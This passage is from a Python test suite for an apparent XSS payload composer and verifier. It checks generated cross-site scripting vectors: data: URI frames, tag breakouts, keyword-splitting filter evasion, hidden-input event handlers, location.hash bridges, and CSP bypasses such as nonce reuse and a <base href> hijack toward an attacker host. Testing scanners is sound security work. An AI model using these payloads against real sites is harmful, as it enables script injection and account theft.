            and hd.get("content-type") == "text/html",
            f"{st} {bd!r}",
        )
    )
    t.append(
        (
            "core_payload strips tail comment",
            _core_payload('"-alert(1)-"<!--vvmabc-->', "vvmabc")
            == '"-alert(1)-"',
            "",
        )
    )
    t.append(
        (
            "core_payload strips in-payload marker",
            _core_payload("<img src=x vvmabc onerror=alert(1)>", "vvmabc")
            == "<img src=x  onerror=alert(1)>",
            "",
        )
    )

    # --- data: protocol composition gating --------------------------------
    sc_full = {c: 100 for c in "'\"<>/%\\;&(){}`=:+-. \t\n"}
    c_data_html = compose("html", "", sc_full, {}, {}, fn_cap=1)
    t.append(
        (
            "data: html ctx emits iframe/object/script data: candidates",
            any(
                'src="data:text/html,<svg onload=' in c["payload"]
                for c in c_data_html
            )
            and any(
                'src="data:text/html;base64,' in c["payload"]
                for c in c_data_html
            )
            and any(
                'src="data:text/javascript,' in c["payload"]
                for c in c_data_html
            )
            and any(
                'data="data:text/html,' in c["payload"] for c in c_data_html
            ),
            str(
                [
                    c["payload"]
                    for c in c_data_html
                    if "data:" in c["payload"]
                ]
            ),
        )
    )
    c_data_iframe = compose(
        "attr_url", '"', sc_full, {}, {},
        fn_cap=1, url_tag="iframe", url_attr="src",
    )
    t.append(
        (
            "data: emitted for iframe src attr_url ctx",
            any(
                c["payload"].startswith("data:text/html,")
                for c in c_data_iframe
            ),
            str(
                [
                    c["payload"]
                    for c in c_data_iframe
                    if "data:" in c["payload"]
                ]
            ),
        )
    )
    c_data_anchor = compose(
        "attr_url", '"', sc_full, {}, {},
        fn_cap=1, url_tag="a", url_attr="href",
    )
    t.append(
        (
            "data: suppressed on <a href> (top-nav blocked)",
            not any("data:" in c["payload"] for c in c_data_anchor),
            str(
                [
                    c["payload"]
                    for c in c_data_anchor
                    if "data:" in c["payload"]
                ]
            ),
        )
    )
    c_data_dom = compose(
        "attr_url", "", sc_full, {}, {}, fn_cap=1, dom_url_sink=True
    )
    t.append(
        (
            "data: suppressed for DOM URL sinks (location.assign)",
            not any("data:" in c["payload"] for c in c_data_dom),
            str([c["payload"] for c in c_data_dom if "data:" in c["payload"]]),
        )
    )
    c_data_gated = compose(
        "html", "", sc_full, {"data_html": False, "data_js": False}, {},
        fn_cap=1,
    )
    t.append(
        (
            "data: candidates disappear when data_html/data_js probes blocked",
            not any("data:" in c["payload"] for c in c_data_gated),
            str(
                [
                    c["payload"]
                    for c in c_data_gated
                    if "data:" in c["payload"]
                ]
            ),
        )
    )

    # --- data: verifier grading ------------------------------------------
    import base64 as _b64

    _b64_svg = _b64.b64encode(b"<svg vvmabc onload=alert(1)>").decode()
    for body, payload, want, label in [
        (
            '<iframe vvmabc src="data:text/html,<svg onload=alert(1)>"></iframe>',
            '<iframe vvmabc src="data:text/html,<svg onload=alert(1)>"></iframe>',
            "V",
            "data: iframe literal html graded V",
        ),
        (
            f'<iframe vvmabc src="data:text/html;base64,{_b64_svg}"></iframe>',
            f'<iframe vvmabc src="data:text/html;base64,{_b64_svg}"></iframe>',
            "V",
            "data: iframe base64 html graded V",
        ),
        (
            '<iframe vvmabc src="data:text/html,%3Csvg%20vvmabc%20onload%3Dalert(1)%3E"></iframe>',
            '<iframe vvmabc src="data:text/html,%3Csvg%20vvmabc%20onload%3Dalert(1)%3E"></iframe>',
            "V",
            "data: iframe pct-encoded html graded V",
        ),
        (
            '<script vvmabc src="data:text/javascript,alert(1)"></script>',
            '<script vvmabc src="data:text/javascript,alert(1)"></script>',
            "V",
            "data: script src text/javascript graded V",
        ),
        (
            '<object vvmabc data="data:text/html,<svg onload=alert(1)>"></object>',
            '<object vvmabc data="data:text/html,<svg onload=alert(1)>"></object>',
            "V",
            "data: object data attr graded V",
        ),
        (
            '<a vvmabc href="data:text/html,<svg onload=alert(1)>">x</a>',
            '<a vvmabc href="data:text/html,<svg onload=alert(1)>">x</a>',
            "R",
            "data: on <a href> graded R (top-nav blocked)",
        ),
        (
            '<form vvmabc action="data:text/html,x"><input></form>',
            '<form vvmabc action="data:text/html,x"><input></form>',
            "R",
            "data: on <form action> graded R (top-nav blocked)",
        ),
        (
            '<iframe vvmabc src="data:text/html,<svg></svg>"></iframe>',
            '<iframe vvmabc src="data:text/html,<svg onload=alert(1)>"></iframe>',
            "R",
            "data: iframe inner markup without live call graded R",
        ),
        (
            '<script vvmabc src="data:text/javascript,alert"></script>',
            '<script vvmabc src="data:text/javascript,alert(1)"></script>',
            "R",
            "data: script husk (name stripped) graded R",
        ),
        (
            '<iframe vvmabc src="data:text/html;base64,!!!"></iframe>',
            '<iframe vvmabc src="data:text/html;base64,!!!"></iframe>',
            "R",
            "data: malformed base64 graded R",
        ),
    ]:
        got = classified(200, f"<body>{body}</body>", payload)
        conf = got["confidence"]
        t.append((label, conf == want, f"want={want} got={conf} | {got['evidence']}"))

    # --- consuming-tag extension ------------------------------------------
    c_xmp = compose("consuming:xmp", "", sc_full, {}, {}, fn_cap=1)
    t.append(
        (
            "consuming:xmp emits close+script/img/nested-trick candidates",
            any(c["payload"].startswith("</xmp><script") for c in c_xmp)
            and any("</xmp><img" in c["payload"] for c in c_xmp)
            and any(
                c["payload"].startswith("<xmp><img title=") for c in c_xmp
            ),
            str([c["payload"] for c in c_xmp]),
        )
    )
    c_noembed = compose("consuming:noembed", "", sc_full, {}, {}, fn_cap=1)
    t.append(
        (
            "consuming:noembed emits breakout candidates",
            any(
                c["payload"].startswith("</noembed><script") for c in c_noembed
            ),
            str([c["payload"] for c in c_noembed]),
        )
    )
    c_template = compose("consuming:template", "", sc_full, {}, {}, fn_cap=1)
    t.append(
        (
            "consuming:template emits close candidates but NOT nested trick "
            "(template is inert DOM, not rawtext)",
            any(
                c["payload"].startswith("</template><script")
                for c in c_template
            )
            and not any(
                c["payload"].startswith("<template><img title=")
                for c in c_template
            ),
            str([c["payload"] for c in c_template]),
        )
    )

    # --- feedback loop: mangle-diff / hypothesize / overlay ----------------
    from core.feedback import hypothesize, mangle_diff, overlay_from_facts

    f_del = mangle_diff(
        "'*alalertert`1`*'/*" + M + "*/",
        M,
        "<html><body><script>var q='*alert`1`*';/*" + M + "*/</script></body></html>",
        M,
        "marker",
    )
    t.append(
        (
            "mangle_diff detects single-pass needle deletion (xss4-style)",
            any(
                f["type"] == "deletion" and f["needle"] == "alert"
                for f in f_del
            )
            and not any(
                f["type"] == "insertion" and ("<" in f.get("text", ""))
                for f in f_del
            ),
            str(f_del),
        )
    )
    hy = hypothesize(
        "'*alalertert`1`*'/*" + M + "*/",
        M,
        [{"type": "deletion", "needle": "alert"}],
        {"comment_close": True, "star": True, "space": True},
        "js_string",
    )
    t.append(
        (
            "hypothesize emits the junction-break winner for recombined needles",
            any("alalertert/**/`1`" in p for p in hy),
            str(hy),
        )
    )
    f_adj = mangle_diff(
        "'-alert`1`-'/*" + M + "*/",
        M,
        "<script>var q='-`1`-';/*" + M + "*/</script>",
        M,
        "marker",
    )
    hy_adj = hypothesize(
        "'-alert`1`-'/*" + M + "*/",
        M,
        f_adj,
        {"comment_close": True, "star": True, "space": True,
         "java_raw_tab": True, "newline": True},
        "js_string",
    )
    t.append(
        (
            "hypothesize emits adjacency-breaks for junction-aware needles",
            any("alert/**/`1`" in p for p in hy_adj)
            and any("alert `1`" in p for p in hy_adj)
            and any("alert\t`1`" in p for p in hy_adj),
            str(hy_adj),
        )
    )
    hy_no_space = hypothesize(
        "'-alert`1`-'/*" + M + "*/",
        M,
        [{"type": "deletion", "needle": "alert"}],
        {"comment_close": True, "star": True, "space": False,
         "java_raw_tab": False, "newline": False},
        "js_string",
    )
    t.append(
        (
            "hypothesize whitespace splices respect the kw gates",
            any("alert/**/`1`" in p for p in hy_no_space)
            and not any("alert `1`" in p for p in hy_no_space)
            and not any("alert\t`1`" in p for p in hy_no_space),
            str(hy_no_space),
        )
    )
    f_enc = mangle_diff(
        "<script>" + M + "</script>",
        M,
        "<body>&lt;script&gt;" + M + "&lt;/script&gt;</body>",
        M,
        "marker",
    )
    t.append(
        (
            "mangle_diff detects per-char html entity encoding",
            any(
                f["type"] == "encoding" and f.get("from") == "<"
                for f in f_enc
            ),
            str(f_enc),
        )
    )
    f_esc = mangle_diff(
        "'-\"-" + M + "-'",
        M,
        "<body>'-\\\"-" + M + "-'</body>",
        M,
        "marker",
    )
    t.append(
        (
            "mangle_diff detects quote escaping",
            any(
                f["type"] == "escaping" and f.get("char") == '"'
                for f in f_esc
            ),
            str(f_esc),
        )
    )
    f_case = mangle_diff(
        "<ScRiPt>" + M,
        M,
        "<body><script>" + M + "</script></body>",
        M,
        "marker",
    )
    t.append(
        (
            "mangle_diff detects case folding",
            any(f["type"] == "casefold" for f in f_case),
            str(f_case),
        )
    )
    f_none = mangle_diff(
        "'-alert`1`-'/*" + M + "*/",
        M,
        "<body>nothing here</body>",
        None,
        "",
    )
    t.append(
        (
            "mangle_diff reports not_reflected when no anchor",
            f_none == [{"type": "not_reflected"}],
            str(f_none),
        )
    )
    lkw, lkwv, lsc, lesc, lmax = overlay_from_facts(
        [
            {"type": "deletion", "needle": "alert"},
            {"type": "escaping", "char": '"'},
            {"type": "casefold", "from": "A", "to": "a"},
            {"type": "truncation", "kept": 40},
        ],
        {"alert": True, "case_script": True, "call_alert": True},
        {"tick_alert": ("alert`1`", "`1`"), "x": ("foo", "foo")},
        {"<": 100},
        set(),
        None,
    )
    t.append(
        (
            "overlay blocks learned needle, records escaping/casefold/max_len",
            lkw.get("alert") is False
            and lkw.get("case_script") is False
            and lkwv.get("tick_alert") == ("alert`1`", "`1`")
            and '"' in lesc
            and lmax == 48,
            str((lkw.get("alert"), lkw.get("case_script"), lesc, lmax)),
        )
    )
    hy_ent = hypothesize(
        "<a href=alert>" + M,
        M,
        [{"type": "deletion", "needle": "alert"}],
        {"hex_ref": True, "char_ref": True, "amp": True},
        "attr",
    )
    hy_ent_js = hypothesize(
        "'-alert`1`-'",
        M,
        [{"type": "deletion", "needle": "alert"}],
        {"hex_ref": True, "char_ref": True, "amp": True},
        "js_string",
    )
    t.append(
        (
            "entity-masked needles only in entity-decoding contexts",
            any("&#x" in p for p in hy_ent)
            and not any("&#x" in p for p in hy_ent_js),
            str(hy_ent_js),
        )
    )

    # --- 1. Hidden Input (<input type="hidden">) Zero-Interaction & Type-Override ---
    ctxs_hid1, q_hid1, _, h_hid1 = inspect_reflection_point(
        '<input type="hidden" name="csrf" value="testing1abc">', "testing1abc"
    )
    ctxs_hid2, q_hid2, _, h_hid2 = inspect_reflection_point(
        '<input name="testing1abc" type="hidden">', "testing1abc"
    )
    t.append(
        (
            "hidden input context detects locked vs overridable type=hidden",
            h_hid1.get("hidden_input") == ["locked"]
            and h_hid2.get("hidden_input") == ["overridable"]
            and ctxs_hid1 == ["attribute value (quotes NOT encoded)"],
            f"h1={h_hid1} h2={h_hid2}",
        )
    )
    c_hid_locked = compose(
        "attr", '"', sc_no_angle, hidden_input="locked", attr_tag="input"
    )
    c_hid_over = compose(
        "attr", '"', sc_no_angle, hidden_input="overridable", attr_tag="input"
    )
    t.append(
        (
            "hidden input locked emits zero-interaction oncontentvisibilityautostatechange (no autofocus/accesskey)",
            any(
                "oncontentvisibilityautostatechange=" in c["payload"]
                and "style=content-visibility:auto" in c["payload"]
                for c in c_hid_locked
            )
            and not any("autofocus" in c["payload"] for c in c_hid_locked)
            and not any("accesskey" in c["payload"] for c in c_hid_locked),
            str([c["payload"] for c in c_hid_locked]),
        )
    )
    t.append(
        (
            "hidden input overridable emits type=text autofocus onfocus AND oncontentvisibilityautostatechange",
            any(
                "type=text autofocus onfocus=" in c["payload"]
                for c in c_hid_over
            )
            and any(
                "oncontentvisibilityautostatechange=" in c["payload"]
                for c in c_hid_over
            )
            and not any("accesskey" in c["payload"] for c in c_hid_over),
            str([c["payload"] for c in c_hid_over]),
        )
    )
    # Verifier grades onfocus on locked <input type="hidden"> as R, but
    # oncontentvisibilityautostatechange + content-visibility:auto or type=text override as V
    v_hid_false = classified(
        200,
        '<input type="hidden" value="" vvmabc autofocus onfocus="alert(1)">',
        '" autofocus onfocus="alert(1)',
    )
    v_hid_cvis = classified(
        200,
        '<input type="hidden" value="" vvmabc style=content-visibility:auto oncontentvisibilityautostatechange="alert(1)">',
        '" style=content-visibility:auto oncontentvisibilityautostatechange="alert(1)',
    )
    v_hid_over = classified(
        200,
        '<input name="" type=text vvmabc autofocus onfocus="alert(1)" type="hidden">',
        '" type=text autofocus onfocus="alert(1)',
    )
    t.append(
        (
            "verifier grades <input type=hidden onfocus> as R, cvis and type=text override as V",
            v_hid_false["confidence"] == "R"
            and v_hid_cvis["confidence"] == "V"
            and v_hid_over["confidence"] == "V",
            f"false={v_hid_false} cvis={v_hid_cvis} over={v_hid_over}",
        )
    )

    # --- Slash-separated attr chains: `/` only separates attributes after a
    # QUOTED value (HTML5 attribute-value-unquoted state swallows `/` into the
    # value). xss2.php profile: ' and / survive; space ; {} " ` () < > dead;
    # alert/prompt/confirm/print removed -> removed-string splitters. ---
    from html.parser import HTMLParser as _HP

    sc_xss2 = {"'": 100, '"': 0, "<": 0, ">": 0, "/": 100, "\\": 0}
    kw_xss2 = {
        "space": False,
        "semicolon": False,
        "braces": False,
        "parentheses": False,
        "backtick": False,
        "interp": False,
        "alert": False,
        "confirm": False,
        "prompt": False,
        "print": False,
        "gen_call": False,
        "gen_tick": False,
    }
    kwv_xss2 = {n: (n, "") for n in ("alert", "confirm", "prompt", "print")}
    c_xss2 = compose(
        "attr",
        "'",
        sc_xss2,
        kw=kw_xss2,
        kwv=kwv_xss2,
        hidden_input="locked",
        attr_tag="input",
    )

    def _attrs_of(payload: str) -> dict:
        got: dict = {}

        class _P(_HP):
            def handle_starttag(self_, tag, attrs):
                got.update(dict(attrs))

        _P().feed(
            "<input type=\"hidden\" name=\"q\" "
            f"value='{payload}' autocomplete=\"off\">"
        )
        return got

    hid0 = c_xss2[0]["payload"] if c_xss2 else ""
    hid_attrs = _attrs_of(hid0)
    v_xss2 = classified(
        200,
        "<input type=\"hidden\" name=\"q\" value=''"
        "/style='content-visibility:auto'"
        "/oncontentvisibilityautostatechange="
        "'throw/**/self.onerror=alert,1&lt;!--vvmabc--&gt;' "
        'autocomplete="off">',
        hid0,
    )
    t.append(
        (
            "slash chains quote mid-chain name=value: xss2 hidden input emits "
            "'/style='cv:auto'/oncontent...='throw/**/self.onerror=alalertert,1 "
            "and verifies V",
            hid0.startswith(
                "'/style='content-visibility:auto'"
                "/oncontentvisibilityautostatechange="
                "'throw/**/self.onerror=alalertert,1"
            )
            and hid_attrs.get("style") == "content-visibility:auto"
            and "oncontentvisibilityautostatechange" in hid_attrs
            and v_xss2["confidence"] == "V",
            str(c_xss2[:2]) + " attrs=" + str(hid_attrs) + f" v={v_xss2}",
        )
    )
    # The same quoting rule applies to type= override, tabindex=1, native
    # src='x', and meta http-equiv='refresh' mid-chain values.
    c_xss2_over = compose(
        "attr",
        "'",
        sc_xss2,
        kw=kw_xss2,
        kwv=kwv_xss2,
        hidden_input="overridable",
        attr_tag="input",
    )
    c_xss2_div = compose(
        "attr", "'", sc_xss2, kw=kw_xss2, kwv=kwv_xss2, attr_tag="div"
    )
    c_xss2_img = compose(
        "attr", "'", sc_xss2, kw=kw_xss2, kwv=kwv_xss2, attr_tag="img"
    )
    c_xss2_meta = compose(
        "attr", "'", sc_xss2, kw=kw_xss2, kwv=kwv_xss2, attr_tag="meta"
    )
    t.append(
        (
            "slash chains: type='text' / tabindex='1' / src='x' / "
            "http-equiv='refresh' quoted mid-chain (unquoted forms die in "
            "attribute-value-unquoted state)",
            any(
                "/type='text'/autofocus/onfocus=" in c["payload"]
                for c in c_xss2_over
            )
            and not any(
                "/type=text/autofocus" in c["payload"] for c in c_xss2_over
            )
            and any(
                "/tabindex='1'/autofocus/onfocus=" in c["payload"]
                for c in c_xss2_div
            )
            and any(
                "/src='x'/onerror=" in c["payload"] for c in c_xss2_img
            )
            and not any(
                "/src=x/onerror" in c["payload"] for c in c_xss2_img
            ),
            f"over={[c['payload'] for c in c_xss2_over[:2]]} "
            f"div={[c['payload'] for c in c_xss2_div[:3]]} "
            f"img={[c['payload'] for c in c_xss2_img[:2]]} "
            f"meta={[c['payload'] for c in c_xss2_meta[:2]]}",
        )
    )

    # --- 2 & 3. Non-focusable tags (div/span/img/body) & native attr handlers ---
    _, _, _, h_div = inspect_reflection_point(
        '<div class="testing1abc">x</div>', "testing1abc"
    )
    c_div = compose("attr", '"', sc_no_angle, attr_tag="div")
    c_img = compose("attr", '"', sc_no_angle, attr_tag="img")
    c_body = compose("attr", '"', sc_no_angle, attr_tag="body")
    t.append(
        (
            "non-focusable <div> attribute injection adds tabindex=1 and oncontentvisibilityautostatechange",
            h_div.get("attr_tag") == ["div"]
            and any(
                "tabindex=1 autofocus onfocus=" in c["payload"]
                for c in c_div
            )
            and any(
                "oncontentvisibilityautostatechange=" in c["payload"]
                for c in c_div
            ),
            str([c["payload"] for c in c_div]),
        )
    )
    t.append(
        (
            "<img> and <body> attribute injection emit native src=x onerror and onload",
            any("src=x onerror=" in c["payload"] for c in c_img)
            and any('onload="alert(1)' in c["payload"] for c in c_body),
            f"img={[c['payload'] for c in c_img[:2]]} body={[c['payload'] for c in c_body[:2]]}",
        )
    )

    # --- 6. <meta> & <head> context injection ---
    _, _, _, h_meta = inspect_reflection_point(
        '<head><meta http-equiv="refresh" content="testing1abc"></head>',
        "testing1abc",
    )
    c_meta_ref = compose(
        "attr", '"', sc_no_angle, attr_tag="meta", meta_refresh=True
    )
    c_meta_plain = compose("attr", '"', sc_no_angle, attr_tag="meta")
    c_head_html = compose("html", "", sc_all, in_head=True)
    v_meta = classified(
        200,
        '<meta vvmabc http-equiv="refresh" content="0;url=javascript:alert(1)">',
        '<meta vvm{id} http-equiv="refresh" content="0;url=javascript:alert(1)">',
    )
    t.append(
        (
            "<meta> and <head> emit http-equiv=refresh / <base> and verify as V",
            h_meta.get("meta_refresh") == ["1"]
            and any(
                c["payload"].startswith("0;url=javascript:alert(1)")
                for c in c_meta_ref
            )
            and any(
                "http-equiv=refresh content=" in c["payload"]
                for c in c_meta_plain
            )
            and any("<meta " in c["payload"] for c in c_head_html)
            and any("<base " in c["payload"] for c in c_head_html)
            and v_meta["confidence"] == "V",
            f"meta_ref={c_meta_ref[:1]} v_meta={v_meta}",
        )
    )

    # --- 4. Short bridges (window.name / location.hash), setTimeout``, atob``, Fragment URL ---
    from core.obfuscators import fragment_and_bridge_funcs
    from core.transport import expand_spec
    from core.types import RequestSpec

    fb_all = fragment_and_bridge_funcs({}, max_len=35)
    t.append(
        (
            "fragment_and_bridge_funcs emits short name bridges, "
            "location.hash fragment URLs, setTimeout``, and atob``",
            "eval(name)" in fb_all
            and "location=name" in fb_all
            and "import(name)" in fb_all
            and "eval(location.hash.slice(1))" in fb_all
            and "location=location.hash.slice(1)" in fb_all
            and "location=location.hash.split`#`[1]" in fb_all
            and "setTimeout`alert\\x281\\x29`" in fb_all
            and "location=atob`amF2YXNjcmlwdDphbGVydCgxKQ`" in fb_all,
            str(fb_all),
        )
    )
    # Verify js_lexer recognizes fragment URL and atob/name navigation sinks
    for js_code, needle_str in (
        ("eval(location.hash.slice(1))/*vvmabc*/", "eval(location.hash.slice(1))"),
        ("location=location.hash.slice(1)/*vvmabc*/", "location=location.hash.slice(1)"),
        ("location=location.hash.split`#`[1]/*vvmabc*/", "location=location.hash.split`#`[1]"),
        ("location=atob`amF2YXNjcmlwdDphbGVydCgxKQ`/*vvmabc*/", "location=atob`amF2YXNjcmlwdDphbGVydCgxKQ`"),
        ("location=name/*vvmabc*/", "location=name"),
        ("setTimeout`alert\\x281\\x29`/*vvmabc*/", "setTimeout`alert\\x281\\x29`"),
    ):
        ok_l, ev_l = js_verify.payload_live_in_js(js_code, needle_str, "vvmabc")
        t.append(
            (
                f"js_lexer verifies live fragment/bridge sink: {needle_str}",
                ok_l is True,
                ev_l,
            )
        )
    # Verify expand_spec automatically appends #alert(1) or #javascript:alert(1) for location.hash payloads
    u_frag1, _, _ = expand_spec(
        RequestSpec(url="http://example.com/?q={xss_testing}"),
        "<svg onload=eval(location.hash.slice(1))>",
    )
    u_frag2, _, _ = expand_spec(
        RequestSpec(url="http://example.com/?q={xss_testing}"),
        "<svg onload=location=location.hash.slice(1)>",
    )
    t.append(
        (
            "expand_spec appends #alert(1) / #javascript:alert(1) for XSS Fragment URL payloads",
            u_frag1.endswith("#alert(1)")
            and u_frag2.endswith("#javascript:alert(1)"),
            f"u1={u_frag1} u2={u_frag2}",
        )
    )

    # --- Bagian 4: Comprehensive CSP Bypass & Verifier Grading ---
    c_csp_nonce = compose(
        "html",
        "",
        sc_all,
        csp="script-src 'nonce-r4nd0m'",
        csp_nonce="r4nd0m",
    )
    t.append(
        (
            "compose emits <script nonce=...> and <base href=...> when CSP uses nonce without base-uri",
            any(
                c["payload"].startswith('<script nonce="r4nd0m"')
                for c in c_csp_nonce
            )
            and any(
                c["payload"].startswith("<base ") and "href=" in c["payload"]
                for c in c_csp_nonce
            ),
            str([c["payload"] for c in c_csp_nonce[:5]]),
        )
    )
    # Framework gadgets must NOT be emitted on general pages, ONLY when frameworks or unsafe-eval CSP is active
    c_general = compose("html", "", sc_all)
    c_fw_angular = compose(
        "html",
        "",
        sc_all,
        csp="script-src 'self' 'unsafe-eval'",
        frameworks=("angular",),
    )
    t.append(
        (
            "CSP framework gadgets isolated: absent in general compose, present when angular/unsafe-eval active",
            not any("constructor.constructor" in c["payload"] for c in c_general)
            and any("constructor(" in c["payload"] for c in c_fw_angular),
            str([c["payload"] for c in c_fw_angular[-3:]]),
        )
    )
    # Verifier CSP grading: under `script-src 'self'` (no 'unsafe-inline'),
    # injected <script> and injected on* handler grade R, while matching nonce or <base> hijack grades V
    v_csp_self_script = classified(
        200,
        "<script vvmabc>alert(1)</script>",
        "<script vvm{id}>alert(1)</script>",
        {"content-security-policy": "script-src 'self'"},
    )
    v_csp_self_attr = classified(
        200,
        "<img src=x vvmabc onerror=alert(1)>",
        "<img src=x vvm{id} onerror=alert(1)>",
        {"content-security-policy": "script-src 'self'"},
    )
    v_csp_nonce_ok = classified(
        200,
        '<script nonce="r4nd0m" vvmabc>alert(1)</script>',
        '<script nonce="r4nd0m" vvm{id}>alert(1)</script>',
        {"content-security-policy": "script-src 'nonce-r4nd0m'"},
    )
    v_csp_base_ok = classified(
        200,
        '<base vvmabc href="//attacker.tld/">',
        '<base vvm{id} href="//attacker.tld/">',
        {"content-security-policy": "script-src 'nonce-r4nd0m'"},
    )
    t.append(
        (
            "verifier blocks inline <script>/on* under script-src 'self' (R) and grades valid nonce / <base> hijack as V",
            v_csp_self_script["confidence"] == "R"
            and v_csp_self_attr["confidence"] == "R"
            and v_csp_nonce_ok["confidence"] == "V"
            and v_csp_base_ok["confidence"] == "V",
            f"self_s={v_csp_self_script['confidence']} self_a={v_csp_self_attr['confidence']} "
            f"nonce={v_csp_nonce_ok['confidence']} base={v_csp_base_ok['confidence']}",
        )
    )

    # --- DOM-walk context detection (--ctxprobe parser) -------------------
    dm = "vvmctx1"
    dom_cases = [
        ("<p>hi vvmctx1 bye</p>", "html body", "", "body text"),
        ("<script>var a='x vvmctx1 y';</script>", "javascript string", "'", "js single-quoted"),
        ('<script>var a="x vvmctx1";</script>', "javascript string", '"', "js double-quoted"),
        ('<script type="application/ld+json">{"q":"vvmctx1"}</script>', "inside script tag", "", "ld+json inert script"),
        ("<title>t vvmctx1</title>", "inside title tag", "", "title rawtext"),
        ("<textarea>x vvmctx1</textarea>", "inside textarea tag", "", "textarea rawtext"),
        ('<div class="a vvmctx1 b">x</div>', "attribute value", '"', "attr double-quoted"),
        ("<div class='a vvmctx1'>x</div>", "attribute value", "'", "attr single-quoted"),
        ("<div x=vvmctx1>y</div>", "attribute value", "", "attr unquoted"),
        ('<img src=x onerror="go(vvmctx1)">', "attribute event-handler value", '"', "on* attr"),
        ('<a href="vvmctx1">x</a>', "attribute url value", '"', "url attr"),
        ('<iframe srcdoc="<p>vvmctx1</p>">x</iframe>', "attribute srcdoc value", '"', "srcdoc attr"),
        ("<!-- c vvmctx1 d -->x", "html comment", "", "html comment"),
        ("<title><script>var a='vvmctx1';</script></title>", "inside title tag", "", "fake script inside title"),
        ("<template><p>vvmctx1</p></template>", "inside template tag", "", "template inert DOM"),
        ('<input type="hidden" value="vvmctx1">', "attribute value", '"', "hidden input attr"),
    ]
    for html, frag, q, label in dom_cases:
        occs = detect_contexts_dom(html, dm)
        t.append(
            (
                f"dom ctx: {label}",
                len(occs) == 1
                and frag in occs[0]["contexts"][0]
                and occs[0]["quote"] == q,
                f"{occs[0] if occs else 'no occurrences'}",
            )
        )
    occs = detect_contexts_dom(
        '<head><meta http-equiv="refresh" content="0;url=vvmctx1"></head>',
        dm,
    )
    t.append(
        (
            "dom ctx: meta-refresh + in_head hints",
            len(occs) == 1
            and occs[0]["hints"].get("meta_refresh") == ["1"]
            and occs[0]["hints"].get("in_head") == ["1"],
            str(occs[:1]),
        )
    )
    occs = detect_contexts_dom(
        '<input type="hidden" value="vvmctx1">', dm
    )
    t.append(
        (
            "dom ctx: hidden_input locked ordering",
            len(occs) == 1
            and occs[0]["hints"].get("hidden_input") == ["locked"],
            str(occs[:1]),
        )
    )
    occs = detect_contexts_dom(
        '<input value="vvmctx1" type="hidden">', dm
    )
    t.append(
        (
            "dom ctx: hidden_input overridable ordering",
            len(occs) == 1
            and occs[0]["hints"].get("hidden_input") == ["overridable"],
            str(occs[:1]),
        )
    )
    occs = detect_contexts_dom(
        "<p>vvmctx1</p><script>var a='vvmctx1'</script><div x='vvmctx1'>",
        dm,
    )
    t.append(
        (
            "dom ctx: 3 occurrences in document order",
            len(occs) == 3
            and "html body" in occs[0]["contexts"][0]
            and "javascript" in occs[1]["contexts"][0]
            and "attribute" in occs[2]["contexts"][0],
            str([o["contexts"] for o in occs]),
        )
    )
    hdr = (
        "<!-- generated_by: send_payloads.py -->\n"
        "<!-- ctx_marker: vvmctx1 -->\n<p>vvmctx1</p>"
    )
    t.append(
        (
            "strip_log_header drops meta comments, keeps body",
            strip_log_header(hdr) == "<p>vvmctx1</p>"
            and len(detect_contexts_dom(strip_log_header(hdr), dm)) == 1,
            "",
        )
    )
    t.append(
        (
            "dom ctx: marker inside metadata comment excluded via header strip",
            len(detect_contexts_dom(strip_log_header(hdr), dm)) == 1
            and len(detect_contexts_dom(hdr, dm)) == 2,
            "",
        )
    )

    # --- attribute-separator mutations (wave-2 alternates) -----------------
    sc = {"'": 100, '"': 100, "<": 100, ">": 100, "/": 100, "\\": 100}
    c_sep_tab = compose(
        "html",
        "",
        sc,
        kw={
            "space": False,
            "img_tag": True,
            "onerror": True,
            "pair_img_onerror": False,
            "tab_sep": True,
        },
    )
    t.append(
        (
            "tab separator emitted when space junction blocked",
            any("\tonerror" in c["payload"] for c in c_sep_tab),
            str([c["payload"] for c in c_sep_tab[:6]]),
        )
    )
    c_sep_slash_only = compose(
        "html",
        "",
        sc,
        kw={"space": False, "img_tag": True, "onerror": True},
    )
    t.append(
        (
            "no ws-separator emission without probe evidence",
            any("/onerror" in c["payload"] for c in c_sep_slash_only)
            and not any("\tonerror" in c["payload"] for c in c_sep_slash_only)
            and not any("\nonerror" in c["payload"] for c in c_sep_slash_only),
            str([c["payload"] for c in c_sep_slash_only[:6]]),
        )
    )
    c_sep_nl = compose(
        "comment",
        "",
        sc,
        kw={
            "space": False,
            "svg_tag": True,
            "onload": True,
            "pair_svg_onload": True,
            "minus": True,
            "newline": True,
        },
    )
    t.append(
        (
            "newline separator emitted in comment breakout",
            any("--><svg\n" in c["payload"] for c in c_sep_nl),
            str([c["payload"] for c in c_sep_nl[:6]]),
        )
    )

    # --- report -----------------------------------------------------------
    bad = [r for r in t if not r[1]]
    for label, ok, det in t:
        print(
            ("PASS " if ok else "FAIL ")
            + label
            + ("  " + det if det and not ok else "")
        )
    print(f"\n{len(t) - len(bad)}/{len(t)} passed")
    return not bad


if __name__ == "__main__":
    sys.exit(0 if run() else 1)
